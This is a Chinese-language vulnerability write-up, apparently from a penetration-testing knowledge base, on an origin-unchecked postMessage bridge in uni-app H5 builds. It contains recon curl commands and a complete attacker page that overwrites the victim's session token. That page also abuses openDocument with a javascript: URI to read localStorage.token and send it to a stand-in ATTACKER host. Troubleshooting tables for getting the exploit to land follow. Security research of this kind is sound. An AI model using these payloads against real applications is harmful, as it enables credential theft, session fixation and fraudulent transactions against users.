# uni-app H5 postMessage 桥无 origin 校验 → 目标源任意 JS 执行 / 客户端会话固定

> 与既有条目 `uniapp-h5-web_invoke_appservice-postmessage-noorigin`（id 555）同根因，但利用点不同、危害更高：
> 该条目结论为「navigateTo(javascript:) 是 no-op，不能升级为脚本执行」；本条目证明
> **`openDocument` 的 `filePath` 才是升级通道**，可在目标源执行任意 JS 并直读 localStorage 凭据。
> 建议两条并存：555 讲 root cause + UI 注入，本条讲升级链。

## 1. 根因（源码判据）

uni-app H5 runtime 在 `chunk-vendors.<hash>.js` 全局注册 message 监听，不校验 `event.origin` / `event.source`：

```js
// 监听器（示例偏移 ~428462）
window.addEventListener("message", function (e) {
  isObject(e.data) && "WEB_INVOKE_APPSERVICE" === e.data.type
    && t.emit("onWebInvokeAppService", e.data.data, e.data.pageId);
});

// 生命周期钩子（示例模块 508e）
function o(t) {
  var n = t.name, r = t.arg;
  "postMessage" === n || uni[n](r);      // 以消息中的 name 动态调用任意 uni API
}
```

关键点：
- `isObject(e.data)` 只要求**普通对象** + `type` 字段正确；
- `uni[n](r)` 是动态派发，`name` 可指向 `setStorage` / `navigateTo` / `openDocument` / `request` 等任意 API；
- 消息发送方 origin 完全不受限。

`uni.openDocument` 在 H5 端的实现是 `window.open(filePath)`（模块 4a3f 形如
`function r(e,n){var r=e.filePath,...;window.open(r),...}`）。因此：
- `filePath` 传外链 → 目标源替攻击者开窗（钓鱼投递面）；
- `filePath` 传 `javascript:` → **在目标源上下文执行任意 JS**（等价 DOM-based XSS / output encoding 缺失）。

## 2. 前置条件

1. 目标为 uni-app（或同族）H5 构建，`chunk-vendors` 含 `WEB_INVOKE_APPSERVICE` 分支且监听器无 origin 比较；
2. 目标响应**未**设置 `X-Frame-Options` / `CSP frame-ancestors`（要 iframe 投递）；否则改用 `window.open` + WindowProxy；
3. uni 运行时已 mounted（message 监听在应用启动时才注册）——攻击页需持续投递或等待；
4. 需要窃取凭据的场景：受害者在该源 `localStorage` 里已有登录 token（登录后即存在）。

## 3. 静态确认

```bash
# 首页找 chunk
curl -sk --noproxy '*' 'https://TARGET/' | grep -o '/static/js/[^"]*'
# 定位监听与派发
curl -sk --noproxy '*' 'https://TARGET/static/js/chunk-vendors.<hash>.js' \
  | grep -o 'WEB_INVOKE_APPSERVICE\|addEventListener("message"\|onWebInvokeAppService'
```

命中后再确认监听器体内**没有** `e.origin` / `e.source` 校验；并 grep `openDocument` 附近是否直接 `window.open(`。

顺带查 iframe 门槛：

```bash
curl -skI 'https://TARGET/' | grep -iE 'x-frame-options|content-security-policy'
```

## 4. 攻击页（任意 origin 托管，示例 http://127.0.0.1:18765/attacker.html）

```html
<!doctype html><meta charset="utf-8">
<iframe id="f" src="https://TARGET/" width="900" height="700"></iframe>
<script>
const f = document.getElementById('f');
const AGGR = 'https://ATTACKER';           // 验证者回连端点
const payloads = [
  // A. 静默覆写 localStorage.token（零点击客户端会话固定）
  {name:'setStorage', arg:{key:'token', data:'ATTACKER_TOKEN'}},

  // B. 任意路由导航
  {name:'navigateTo', arg:{url:'/pages/help/index?x=MARK'}},

  // C. 目标源 window.open 任意外链（钓鱼投递）
  {name:'openDocument', arg:{filePath: AGGR + '/landing'}},

  // D. javascript: URI 在目标源执行任意 JS，读取 token 外带
  {name:'openDocument', arg:{filePath:
    "javascript:(function(){var t=localStorage.getItem('token');" +
    "(new Image).src='" + AGGR + "/expose?t='+encodeURIComponent(t)})()"}}
];

// 必须持续投递：uni 运行时 mounted 后监听才生效
setInterval(() => payloads.forEach(p =>
  f.contentWindow.postMessage({type:'WEB_INVOKE_APPSERVICE', data:p, pageId:1}, '*')
), 500);
</script>
```

window.open 版本同理：

```js
var w = window.open('https://TARGET/', 'victim');
setInterval(() => w.postMessage({type:'WEB_INVOKE_APPSERVICE',
  data:{name:'openDocument', arg:{filePath:'javascript:...'}}, pageId:1}, '*'), 500);
```

## 5. 判据（怎么算成立）

跨源页面**读不到** iframe 的 localStorage，必须用浏览器自动化在 frame 内取证：

| 动作 | 判据 |
| --- | --- |
| setStorage | Playwright `frame.evaluate(() => localStorage.getItem('token'))` 由原值变为攻击者哨兵 |
| navigateTo | `frame.url()` / iframe.src 出现注入的 hash 路由（如 `#/pages/help/index?x=MARK`） |
| openDocument 外链 | 验证者 http 日志出现 `/landing` 请求（`window.open` 原样打开即算） |
| openDocument javascript: | 验证者日志出现 `/expose?t=<目标源 token 原值>`；且攻击者页**自身 origin 的 localStorage 为 null**（排除"读到的是攻击页自己的"），回连值与该源真实 token 一致 |

最强闭环：用受害者在目标源的 token 调一次业务接口（如 `/user/*`、余额/提现）返回 200，即 token 已泄露且可复用。

## 6. 阴性对照（必做，否则判据是噪声）

- `type` 写错 / 缺 `type` → 无反应；
- `data` 非普通对象（字符串、null）→ 被 `isObject` 挡掉；
- `setStorageSync` 传对象式 `{key,value}` → 该构建签名不同，不改写；
- `navigateTo` 传 `javascript:` / 外链 → 多数构建 no-op（**不要**用它判断能否 XSS）。

## 7. 常见失败原因

| 现象 | 原因 / 处理 |
| --- | --- |
| 消息完全无反应 | 目标不是 uni-app H5；或投递早于应用启动（保持 500ms 重复投递 3 次以上） |
| iframe 白屏 / 拒绝嵌入 | 有 XFO/CSP frame-ancestors；改 `window.open` 拿 WindowProxy |
| setStorage 无效 | 该构建参数是 `{key, data}`（不是 `{key,value}`）；先抓一次正常调用看签名 |
| javascript: 时好时坏 | 新窗口/timing 敏感；单发可能落空，持续重复投递（实测 3 次加载 2 次命中） |
| openDocument 无反应 | 该构建 H5 端未实现 openDocument；换 `downloadFile`/`request` 等 API 做动作证明 |
| 回连 token 为空 | 受害者未登录（localStorage 无 token），或 JS 实际在攻击页 origin 执行（检查回连来源与自己页面的 localStorage） |

## 8. 影响与边界

- **同源任意 JS 执行**：可直接读 `localStorage` 中的 token / 用户信息 / 历史订单，或代受害者发起转账、提现、改绑等操作；配合 SPA 的 `authorization: bearer <token>` 拦截器即以受害者身份打后端。
- **客户端会话固定**：`setStorage('token', 攻击者token)` 后，受害者后续所有 `/user/*`、资金请求都带攻击者 bearer；典型杀伤=受害者充值/提现被记到攻击者账下，或诱导受害者在攻击者账号内操作。
- **边界**：token 在服务端的接受性需按目标实测（若业务 API 不在授权范围，只记录客户端事实，不宣称账户接管）；`javascript:` 对启动时序敏感，属可重复复现但不是 100% 单发命中。

## 9. 参考（实测环境）

- 受害页：`https://TARGET/`（H5 SPA，hash 路由）；
- 验证者页：`http://127.0.0.1:18765/attacker.html`；
- Chrome 157 headless + Playwright 1.64.1，业务 API 全部本地 route 伪造、WebSocket 桩关闭、零真实出网；
- 原始证据：`rt6.json`（四个动作 + 阴性对照）、`rt2.json`、`rt3.json`、`attacker3.html`。